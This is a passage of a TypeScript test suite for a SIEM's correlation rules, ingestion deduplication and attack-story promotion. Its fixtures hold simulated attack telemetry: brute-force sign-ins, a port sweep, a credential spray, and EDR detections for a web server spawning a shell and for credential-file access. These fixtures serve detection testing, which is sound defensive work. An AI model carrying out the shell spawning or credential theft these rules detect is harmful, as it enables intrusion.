        await ingest(
          'syslog',
          Array.from({ length: BUSY }, (_, i) => other(i))
        );
        await ingest('syslog', [ssh(20, true, 'alice', '198.51.100.10', 5_000), other(BUSY)]);
        expect(await ruleHits(db, 'siem:sign_in_after_guessing')).toEqual([{ hits_24h: 1 }]);
      }));

    it('follows each AWS user in a batch through a console sign-in', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        const login = (secondsAgo: number, success: boolean, user: string, ip: string, i = 0) => ({
          eventID: `demo-${user}-${secondsAgo}-${i}`,
          eventTime: at(secondsAgo),
          eventSource: 'signin.amazonaws.com',
          eventName: 'ConsoleLogin',
          awsRegion: 'us-east-1',
          sourceIPAddress: ip,
          userIdentity: {
            type: 'IAMUser',
            accountId: '000000000000',
            userName: user,
            ...(success ? { arn: `arn:aws:iam::000000000000:user/engineering/${user}` } : {}),
          },
          responseElements: { ConsoleLogin: success ? 'Success' : 'Failure' },
        });
        const other = (i: number) => login(100 + (i % 100), false, 'bob', '203.0.113.9', i);
        await ingest(
          'cloud_audit',
          Array.from({ length: 12 }, (_, i) => login(1_200 + i, false, 'alice', '198.51.100.10'))
        );
        await ingest(
          'cloud_audit',
          Array.from({ length: BUSY }, (_, i) => other(i))
        );
        await ingest('cloud_audit', [login(20, true, 'alice', '198.51.100.10'), other(BUSY)]);
        expect(await ruleHits(db, 'siem:aws_sign_in_after_guessing')).toEqual([{ hits_24h: 1 }]);
      }));

    it('counts each distinct value, however often it repeats', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        const flow = (secondsAgo: number, host: number, port: number) => {
          const start = Math.floor(NOW.getTime() / 1000) - secondsAgo;
          return `2 000000000000 eni-0demo 10.0.0.5 10.0.1.${host} ${port} 22 6 5 400 ${start} ${start + 5} ACCEPT OK`;
        };
        await ingest(
          'network_flow',
          Array.from({ length: 19 }, (_, i) => flow(400 + i, i + 1, 40_000 + i))
        );
        await ingest(
          'network_flow',
          Array.from({ length: BUSY }, (_, i) => flow(100 + (i % 100), 1, 41_000 + i))
        );
        expect(await ruleHits(db, 'siem:internal_port_sweep')).toEqual([]);
        await ingest('network_flow', [flow(20, 20, 40_100)]);
        expect(await ruleHits(db, 'siem:internal_port_sweep')).toEqual([{ hits_24h: 1 }]);
      }));

    it('still counts the newest events when thousands of addresses share a batch', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        const crowd = (secondsAgo: number, port: number) =>
          Array.from({ length: BUSY }, (_, i) =>
            ssh(secondsAgo, false, 'bob', `10.9.${i >> 8}.${i % 256}`, port)
          );
        await ingest('syslog', crowd(200, 1_000));
        await ingest(
          'syslog',
          Array.from({ length: 12 }, (_, i) =>
            ssh(60 + i, false, 'alice', '198.51.100.10', 4_000 + i)
          )
        );
        await ingest('syslog', [
          ssh(20, true, 'alice', '198.51.100.10', 5_000),
          ...crowd(20, 2_000).map((line) => line.replace('Failed', 'Accepted')),
        ]);
        expect(await ruleHits(db, 'siem:sign_in_after_guessing')).toEqual([{ hits_24h: 1 }]);
      }));

    it('shares the limit by any field a rule can use', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        const accountId = await insertAccount(db, { role: 'admin' });
        const admin = ctxFor(
          db,
          { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
          NOW
        );
        const groups = [['src_ip', 'http_status', 'tags'], ['http_path', 'attrs.ray_id'], ['host']];
        for (const [i, field] of [...SIEM_RULE_FIELDS, 'attrs.ray_id', 'attrs.none'].entries())
          await invokeWith(siemCapabilities, admin, 'siem.rule_save', {
            rule_key: `custom:by_field_${i}`,
            title: `Requests by ${field}`,
            description: 'Counts requests to the demo shop.',
            severity: 'low',
            definition: {
              mode: 'threshold',
              where: [{ field: 'source_type', equals: 'waf_http' }],
              group_by: groups[i % groups.length],
              window_seconds: 300,
              threshold: 1,
              distinct_field: field,
            },
          });
        const request = (i: number) => ({
          RayID: 'demo-ray',
          EdgeStartTimestamp: at(20 + (i % 100)),
          ClientIP: '198.51.100.10',
          ClientRequestHost: 'shop.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: '/catalog',
          ClientRequestUserAgent: `demo ${i}`,
          EdgeResponseStatus: 200,
        });
        await ingest(
          'waf_http',
          Array.from({ length: BUSY }, (_, i) => request(i))
        );
        await ingest('waf_http', [request(BUSY)]);
        const saved = await db<{ title: string; hits_24h: number }[]>`
          select title, hits_24h from public.siem_correlation_rules
          where rule_key like 'custom:by_field_%' and hits_24h <> 1`;
        expect(saved.map((rule) => rule.title)).toEqual([]);
      }));

    it('reports a burst once an hour, however long it goes on', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        const hour = Math.floor(NOW.getTime() / 3_600_000) * 3_600_000 - 3_600_000;
        const hits: number[] = [];
        for (let i = 0; i < 20; i += 1) {
          const record = k8s(0, 'secrets', `secret-${i}`, `burst-${i}`);
          record.requestReceivedTimestamp = new Date(hour + i * 70_000).toISOString();
          hits.push(await ingest('k8s_audit', [record]));
        }
        expect(hits).toEqual(Array.from({ length: 20 }, (_, i) => (i === 4 ? 1 : 0)));
      }));

    it('reports each hour of activity that goes on with long pauses', () =>
      withRuntimeTestDb(async (db) => {
        const accountId = await insertAccount(db, { role: 'admin' });
        await invokeWith(
          siemCapabilities,
          ctxFor(
            db,
            { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
            NOW
          ),
          'siem.rule_save',
          {
            rule_key: 'custom:any_read',
            title: 'Any read',
            description: 'Once an hour.',
            severity: 'low',
            definition: {
              mode: 'threshold',
              group_by: ['actor'],
              window_seconds: 3600,
              threshold: 1,
              where: [{ field: 'source_type', equals: 'k8s_audit' }],
            },
          }
        );
        const ingest = ingestAs(db);
        const hour = Math.floor(NOW.getTime() / 3_600_000) * 3_600_000 - 3 * 3_600_000;
        const hits: number[] = [];
        for (const minute of [5, 55, 105, 110, 160]) {
          const record = k8s(0, 'pods', `pod-${minute}`, `pod-${minute}`);
          record.requestReceivedTimestamp = new Date(hour + minute * 60_000).toISOString();
          hits.push(await ingest('k8s_audit', [record]));
        }
        expect(hits).toEqual([1, 0, 1, 0, 1]);
      }));

    it('reports a smaller burst in the hour after a larger one', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        const hour = Math.floor(NOW.getTime() / 3_600_000) * 3_600_000 - 3_600_000;
        const read = (seconds: number, id: string) => {
          const record = k8s(0, 'secrets', `secret-${id}`, id);
          record.requestReceivedTimestamp = new Date(hour + seconds * 1_000).toISOString();
          return record;
        };
        const burst = (from: number, count: number, id: string) =>
          Array.from({ length: count }, (_, i) => read(from + i, `${id}-${i}`));
        expect(await ingest('k8s_audit', burst(-60, 9, 'first'))).toBe(1);
        expect(await ingest('k8s_audit', burst(400, 5, 'second'))).toBe(1);
        expect(await ingest('k8s_audit', [read(420, 'late')])).toBe(0);
      }));

    it('compares conditions without regard to case, as the rule does', () =>
      withRuntimeTestDb(async (db) => {
        const accountId = await insertAccount(db, { role: 'admin' });
        const admin = ctxFor(
          db,
          { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
          NOW
        );
        await invokeWith(siemCapabilities, admin, 'siem.rule_save', {
          rule_key: 'custom:mixed_case',
          title: 'Mixed case conditions',
          description: 'Two reads of the same pod.',
          severity: 'low',
          definition: {
            mode: 'threshold',
            group_by: ['target', 'src_ip'],
            window_seconds: 300,
            threshold: 2,
            where: [
              { field: 'source_type', equals: 'K8S_Audit' },
              { field: 'tags', in: ['K8S_Audit'] },
              { field: 'action', equals: 'GET:Pods' },
              { field: 'outcome', equals: 'denied', negate: true },
            ],
          },
        });
        const ingest = ingestAs(db);
        expect(await ingest('k8s_audit', [k8s(60, 'pods', 'web-1', 'first')])).toBe(0);
        expect(await ingest('k8s_audit', [k8s(50, 'pods', 'web-2', 'other')])).toBe(0);
        expect(await ingest('k8s_audit', [k8s(40, 'pods', 'web-1', 'second')])).toBe(1);
      }));

    it('finds stored tags, actions and groups in the letter case they arrived in', () =>
      withRuntimeTestDb(async (db) => {
        const accountId = await insertAccount(db, { role: 'admin' });
        const admin = ctxFor(
          db,
          { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
          NOW
        );
        const save = (key: string, groupBy: string[], where: Record<string, unknown>[]) =>
          invokeWith(siemCapabilities, admin, 'siem.rule_save', {
            rule_key: `custom:${key}`,
            title: key,
            description: 'Two events.',
            severity: 'low',
            definition: {
              mode: 'threshold',
              group_by: groupBy,
              window_seconds: 300,
              threshold: 2,
              where,
            },
          });
        await save('any_case', ['actor'], [{ field: 'tags', equals: 'ns:demo' }]);
        await save(
          'exact_case',
          ['actor'],
          [{ field: 'tags', equals: 'ns:Demo', case_insensitive: false }]
        );
        await save('accents', ['host', 'actor'], [{ field: 'action', equals: '\u00c9chec' }]);
        const ingest = ingestAs(db);
        const pod = (secondsAgo: number, id: string) => {
          const record = k8s(secondsAgo, 'pods', id, id);
          record.objectRef.namespace = 'Demo';
          return record;
        };
        expect(await ingest('k8s_audit', [pod(60, 'one')])).toBe(0);
        expect(await ingest('k8s_audit', [pod(50, 'two')])).toBe(2);
        const audit = (secondsAgo: number) => ({
          '@timestamp': at(secondsAgo),
          action: '\u00c9chec',
          actor: 'J\u00d6RG',
          org: 'acme',
          repo: 'acme/api',
        });
        expect(await ingest('scm_audit', [audit(60)])).toBe(0);
        expect(await ingest('scm_audit', [audit(50)])).toBe(1);
        // PostgreSQL may not fold these letters, so the rule has to see the stored event and compare.
        const ana = { ...audit(40), actor: 'ANA\u00cfS' };
        expect(await ingest('scm_audit', [ana])).toBe(0);
        const other = { ...audit(30), action: '\u00e9CHEC', actor: 'ana\u00efs' };
        expect(await ingest('scm_audit', [other])).toBe(1);
      }));
  });

  it('tracks rolling 24h hits_24h in siem.rules_list and excludes matches older than 24 hours for custom and built-in rules', () =>
    withRuntimeTestDb(async (db) => {
      const accountId = await insertAccount(db, { role: 'admin' });
      const adminActor = {
        kind: 'account' as const,
        id: accountId,
        scopes: ['read', 'triage', 'run', 'admin'] as ('read' | 'triage' | 'run' | 'admin')[],
      };
      const readActor = tokenActor('00000000-0000-4000-8000-000000000063', ['read']);

      const tOld = new Date(NOW.getTime() - 25 * 3_600_000); // 25 hours before NOW
      const tRecent = new Date(NOW.getTime() - 2 * 3_600_000); // 2 hours before NOW
      const tLater = new Date(NOW.getTime() + 23 * 3_600_000); // 25 hours after tRecent

      await invokeWith(siemCapabilities, ctxFor(db, adminActor, tOld), 'siem.rule_save', {
        rule_key: 'custom:rolling_24h_probe',
        title: 'Rolling 24h probe',
        description: 'Tracks probes to /rolling-admin.',
        severity: 'high',
        enabled: true,
        mitre_techniques: ['T1595'],
        definition: {
          mode: 'single',
          where: [{ field: 'http_path', prefix: '/rolling-admin' }],
        },
      });

      const mkCustomWaf = (at: Date, ray: string) => ({
        RayID: ray,
        EdgeStartTimestamp: at.toISOString(),
        ClientIP: '203.0.113.20',
        ClientRequestHost: 'rolling.example.com',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/rolling-admin/config',
        EdgeResponseStatus: 403,
        FirewallMatchesActions: ['block'],
      });
      const mkRootCloudTrail = (at: Date, id: string) => ({
        eventID: id,
        eventTime: at.toISOString(),
        eventSource: 'signin.amazonaws.com',
        eventName: 'ConsoleLogin',
        awsRegion: 'us-east-1',
        sourceIPAddress: '203.0.113.21',
        userIdentity: { type: 'Root', arn: 'arn:aws:iam::111122223333:root' },
      });

      // Ingest at T - 25h: both custom and built-in rules hit once.
      await invokeWith(siemCapabilities, ctxFor(db, adminActor, tOld), 'siem.ingest', {
        format: 'auto',
        records: [mkCustomWaf(tOld, 'ray-old-1'), mkRootCloudTrail(tOld, 'ct-old-1')],
      });

      // Ingest at T - 2h: both custom and built-in rules hit again (at T - 2h, tOld is 23h old).
      await invokeWith(siemCapabilities, ctxFor(db, adminActor, tRecent), 'siem.ingest', {
        format: 'auto',
        records: [mkCustomWaf(tRecent, 'ray-rec-1'), mkRootCloudTrail(tRecent, 'ct-rec-1')],
      });

      const rulesSchema = z.object({
        items: z.array(siemRuleViewSchema),
        builtin_count: z.int(),
        custom_count: z.int(),
        enabled_count: z.int(),
      });

      // At T - 2h, both hits (T - 25h and T - 2h) are within 24h -> hits_24h === 2.
      const atRecent = rulesSchema.parse(
        await invokeWith(siemCapabilities, ctxFor(db, readActor, tRecent), 'siem.rules_list', {})
      );
      expect(atRecent.items.find((r) => r.rule_key === 'custom:rolling_24h_probe')?.hits_24h).toBe(
        2
      );
      expect(
        atRecent.items.find((r) => r.rule_key === 'siem:cloudtrail_root_console_login')?.hits_24h
      ).toBe(2);

      // At NOW, tOld (25h ago) has aged out -> ONLY the tRecent hit counts (hits_24h === 1).
      const atNow = rulesSchema.parse(
        await invokeWith(siemCapabilities, ctxFor(db, readActor, NOW), 'siem.rules_list', {})
      );
      expect(atNow.items.find((r) => r.rule_key === 'custom:rolling_24h_probe')?.hits_24h).toBe(1);
      expect(
        atNow.items.find((r) => r.rule_key === 'siem:cloudtrail_root_console_login')?.hits_24h
      ).toBe(1);

      // At NOW + 23h (with no new ingest), tRecent has also aged out -> hits_24h === 0.
      const atLater = rulesSchema.parse(
        await invokeWith(siemCapabilities, ctxFor(db, readActor, tLater), 'siem.rules_list', {})
      );
      expect(atLater.items.find((r) => r.rule_key === 'custom:rolling_24h_probe')?.hits_24h).toBe(
        0
      );
      expect(
        atLater.items.find((r) => r.rule_key === 'siem:cloudtrail_root_console_login')?.hits_24h
      ).toBe(0);
    }));

  it('deduplicates retried timestamp-free SIEM batches without inserting duplicate rows or double-counting rollups', () =>
    withRuntimeTestDb(async (db) => {
      const runActor = tokenActor('00000000-0000-4000-8000-000000000064', ['run']);
      const t1 = NOW;
      const t2 = new Date(NOW.getTime() + 15_000);
      const t3 = new Date(NOW.getTime() + 3_600_000);

      const timestampFreeBatch = [
        'CEF:0|Northwind|EdgeWAF|1.0|WAF-100|SQLi Blocked|8|src=203.0.113.66 dst=198.51.100.10 act=block msg=No timestamp CEF',
        {
          RayID: 'ray-no-ts-001',
          ClientIP: '203.0.113.66',
          ClientRequestHost: 'nots.example.com',
          ClientRequestMethod: 'POST',
          ClientRequestURI: '/api/v1/submit',
          EdgeResponseStatus: 403,
          FirewallMatchesActions: ['block'],
        },
      ];

      const first = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, ctxFor(db, runActor, t1), 'siem.ingest', {
          format: 'auto',
          source_name: 'ts-free-edge',
          records: timestampFreeBatch,
        })
      );
      expect(first.accepted).toBe(2);
      expect(first.inserted).toBe(2);
      expect(first.duplicates).toBe(0);

      // Retrying 15 seconds later and 1 hour later MUST report duplicates and insert 0 rows.
      for (const retryAt of [t2, t3]) {
        const retry = siemIngestOutputSchema.parse(
          await invokeWith(siemCapabilities, ctxFor(db, runActor, retryAt), 'siem.ingest', {
            format: 'auto',
            source_name: 'ts-free-edge',
            records: timestampFreeBatch,
          })
        );
        expect(retry.accepted).toBe(2);
        expect(retry.inserted).toBe(0);
        expect(retry.duplicates).toBe(2);
      }

      const [countRow] = await db<{ n: number }[]>`
        select count(*)::int as n from public.siem_events`;
      expect(countRow?.n).toBe(2);
    }));

  it('correlates real generated behavioral CIDR-subject network insights (IPv4 and IPv6) with SIEM events in attack stories', () =>
    withRuntimeTestDb(async (db) => {
      const accountId = await insertAccount(db, { role: 'admin' });
      const adminCtx = ctxFor(
        db,
        { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
        NOW
      );
      const readCtx = ctxFor(db, tokenActor('00000000-0000-4000-8000-000000000065', ['read']), NOW);

      // Seed anonymous credential-spray activity from both an IPv4 /24 and an IPv6 /48 network
      // so behavior.analyze generates REAL network insights with CIDR subjects and no host/src_ip in evidence.
      for (let i = 0; i < 14; i += 1) {
        const at = new Date(NOW.getTime() - (20 - i) * 30_000);
        await db`
          insert into events (
            source, actor_kind, actor_id, target_kind, target_id, at, action, outcome,
            ip, asn, country, user_agent, address_lists, ingest_key
          )
          values
            (
              'edge-auth', 'anonymous', null, 'user', ${'v4-victim-' + String(i)},
              ${at}, 'sign_in_failed', 'failure',
              '203.0.113.55', 65501, 'CN', 'SprayTool/1.0', array['feodo']::text[],
              ${'cidr-v4-' + String(i)}
            ),
            (
              'edge-auth', 'anonymous', null, 'user', ${'v6-victim-' + String(i)},
              ${at}, 'sign_in_failed', 'failure',
              '2001:db8:abcd:1::55', 65502, 'CN', 'SprayTool/1.0', array['feodo']::text[],
              ${'cidr-v6-' + String(i)}
            )`;
      }

      await invokeWith(behaviorCapabilities, adminCtx, 'behavior.analyze', { window: '24h' });

      const generatedInsights = await db<
        { subject_kind: string; subject_id: string; evidence: Record<string, unknown> }[]
      >`
        select subject_kind, subject_id, evidence
        from public.behavioral_insights
        where subject_kind = 'network'
        order by subject_id asc`;
      expect(generatedInsights.map((r) => r.subject_id)).toEqual([
        '2001:db8:abcd::/48',
        '203.0.113.0/24',
      ]);
      for (const row of generatedInsights) {
        expect(row.evidence.host).toBeUndefined();
        expect(row.evidence.hostname).toBeUndefined();
        expect(row.evidence.src_ip).toBeUndefined();
        expect(row.evidence.ip).toBeUndefined();
      }

      // Ingest SIEM WAF events from DIFFERENT IPs inside those exact IPv4 /24 and IPv6 /48 CIDRs.
      await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
        format: 'waf_http',
        source_name: 'cidr-story-waf',
        records: [
          {
            RayID: 'ray-cidr-v4',
            EdgeStartTimestamp: new Date(NOW.getTime() - 120_000).toISOString(),
            ClientIP: '203.0.113.99',
            ClientRequestHost: 'v4-app.example.com',
            ClientRequestMethod: 'POST',
            ClientRequestURI: '/api/v1/auth',
            EdgeResponseStatus: 403,
            FirewallMatchesActions: ['block'],
            FirewallMatchesRuleIDs: ['waf-v4-spray'],
          },
          {
            RayID: 'ray-cidr-v6',
            EdgeStartTimestamp: new Date(NOW.getTime() - 90_000).toISOString(),
            ClientIP: '2001:db8:abcd:2::42',
            ClientRequestHost: 'v6-app.example.com',
            ClientRequestMethod: 'POST',
            ClientRequestURI: '/api/v1/auth',
            EdgeResponseStatus: 403,
            FirewallMatchesActions: ['block'],
            FirewallMatchesRuleIDs: ['waf-v6-spray'],
          },
        ],
      });

      const storiesRes = z
        .object({
          stories: z.array(
            z.object({
              story_id: z.string(),
              layers: z.array(z.string()),
              shared_entities: z.array(untrustedTextSchema),
            })
          ),
        })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.attack_stories', { hours: 24 }));

      const v4Story = storiesRes.stories.find(
        (s) =>
          s.layers.includes('waf_siem') &&
          s.layers.includes('behavioral_ml') &&
          s.shared_entities.some((e) => e.text === 'src_ip:203.0.113.99')
      );
      const v6Story = storiesRes.stories.find(
        (s) =>
          s.layers.includes('waf_siem') &&
          s.layers.includes('behavioral_ml') &&
          s.shared_entities.some((e) => e.text === 'src_ip:2001:db8:abcd:2::42')
      );
      expect(v4Story).toBeDefined();
      expect(v6Story).toBeDefined();
    }));

  it('anchors recurring EDR detections by last_seen_at in attack stories and promotes stories idempotently without overwriting existing case links', () =>
    withRuntimeTestDb(async (db) => {
      const accountId = await insertAccount(db, { role: 'admin' });
      const adminCtx = ctxFor(
        db,
        { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
        NOW
      );
      const readCtx = ctxFor(db, tokenActor('00000000-0000-4000-8000-000000000066', ['read']), NOW);

      // Seed an older EDR detection (first_seen_at = NOW - 72h) that recurred at NOW - 5m.
      const firstSeenOld = new Date(NOW.getTime() - 72 * 3_600_000);
      const wafEventAt = new Date(NOW.getTime() - 10 * 60_000);
      const edrRecurredAt = new Date(NOW.getTime() - 5 * 60_000);

      await db`
        insert into public.edr_detections (
          fingerprint, rule_id, hostname, severity, status, title, summary,
          mitre_techniques, process_chain, runtime_evidence, event_count,
          first_seen_at, last_seen_at
        )
        values (
          ${'e'.repeat(64)},
          'edr:web_or_db_spawns_shell',
          'recur-api.example.com',
          'critical',
          'open',
          'Service process nginx spawned bash',
          'Recurring web shell spawn on recur-api.example.com.',
          array['T1190', 'T1059.004']::text[],
          '[]'::jsonb,
          ${db.json({ event_kind: 'process_exec', comm: 'bash', pid: 510, ppid: 500, uid: 1000 })},
          4,
          ${firstSeenOld},
          ${edrRecurredAt}
        )`;

      // Seed a second detection on the same host ALREADY linked to a separate pre-existing case.
      const [otherCase] = await db<{ id: string }[]>`
        insert into public.cases (title, severity, written_by_kind)
        values ('Pre-existing unrelated investigation', 'high', 'system')
        returning id`;
      await db`
        insert into public.edr_detections (
          fingerprint, rule_id, hostname, severity, status, title, summary,
          mitre_techniques, process_chain, runtime_evidence, event_count,
          case_id, first_seen_at, last_seen_at
        )
        values (
          ${'f'.repeat(64)},
          'edr:credential_file_access',
          'recur-api.example.com',
          'high',
          'investigating',
          'Sensitive credential file accessed',
          'Already tracked under pre-existing case.',
          array['T1552.001']::text[],
          '[]'::jsonb,
          ${db.json({ event_kind: 'file_access', comm: 'cat', pid: 520, ppid: 510, uid: 1000 })},
          1,
          ${otherCase!.id}::uuid,
          ${wafEventAt},
          ${edrRecurredAt}
        )`;

      // Ingest a SIEM WAF event at NOW - 10m on the same host.
      await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
        format: 'waf_http',
        source_name: 'recur-waf',
        records: [
          {
            RayID: 'ray-recur-001',
            EdgeStartTimestamp: wafEventAt.toISOString(),
            ClientIP: '203.0.113.144',
            ClientRequestHost: 'recur-api.example.com',
            ClientRequestMethod: 'POST',
            ClientRequestURI: '/api/v1/export',
            EdgeResponseStatus: 403,
            FirewallMatchesActions: ['block'],
            FirewallMatchesRuleIDs: ['waf-rce-001'],
          },
        ],
      });

      const storiesRes = z
        .object({
          stories: z.array(
            z.object({
              story_id: z.string(),
              layers: z.array(z.string()),
              timeline: z.array(
                z.object({
                  at: z.string(),
                  layer: z.string(),
                  title: untrustedTextSchema,
                })
              ),
            })
          ),
        })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.attack_stories', { hours: 24 }));

      const story = storiesRes.stories.find(
        (s) => s.layers.includes('waf_siem') && s.layers.includes('ebpf_edr')
      );
      expect(story).toBeDefined();
      const wafIdx = story!.timeline.findIndex((e) => e.layer === 'waf_siem');
      const edrIdx = story!.timeline.findIndex(
        (e) => e.layer === 'ebpf_edr' && e.title.text.includes('nginx spawned bash')
      );
      expect(wafIdx).toBeGreaterThanOrEqual(0);
      expect(edrIdx).toBeGreaterThan(wafIdx);
      expect(story!.timeline[edrIdx]?.at).toBe(edrRecurredAt.toISOString());

      // Promote once by pivot_key, then repeatedly by pivot_key and by story_id -> 100% idempotent!
      const p1 = siemStoryPromote.output.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.story_promote', {
          pivot_key: 'host:recur-api.example.com',
          hours: 24,
        })
      );
      expect(p1.linked_edr_count).toBe(1);

      const p2 = siemStoryPromote.output.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.story_promote', {
          pivot_key: 'host:recur-api.example.com',
          hours: 24,
        })
      );
      const p3 = siemStoryPromote.output.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.story_promote', {
          pivot_key: story!.story_id,
          hours: 24,
        })
      );

      expect(p2.case_id).toBe(p1.case_id);
      expect(p3.case_id).toBe(p1.case_id);
      expect(p2.linked_edr_count).toBe(0);
      expect(p3.linked_edr_count).toBe(0);

      // Verify only ONE attack-story case and ONE promotion note were created.
      const storyCases = await db<{ id: string }[]>`
        select id from public.cases
        where evidence @> ${db.json([{ kind: 'cross_layer_attack_story', story_key: story!.story_id }])}`;
      expect(storyCases).toHaveLength(1);
      const notes = await db<{ id: string }[]>`
        select id from public.case_notes where case_id = ${p1.case_id}::uuid`;
      expect(notes).toHaveLength(1);

      // Verify the pre-linked EDR detection retained its original unrelated case_id.
      const [preLinked] = await db<{ case_id: string | null }[]>`
        select case_id from public.edr_detections where fingerprint = ${'f'.repeat(64)}`;
      expect(preLinked?.case_id).toBe(otherCase!.id);
    }));
});
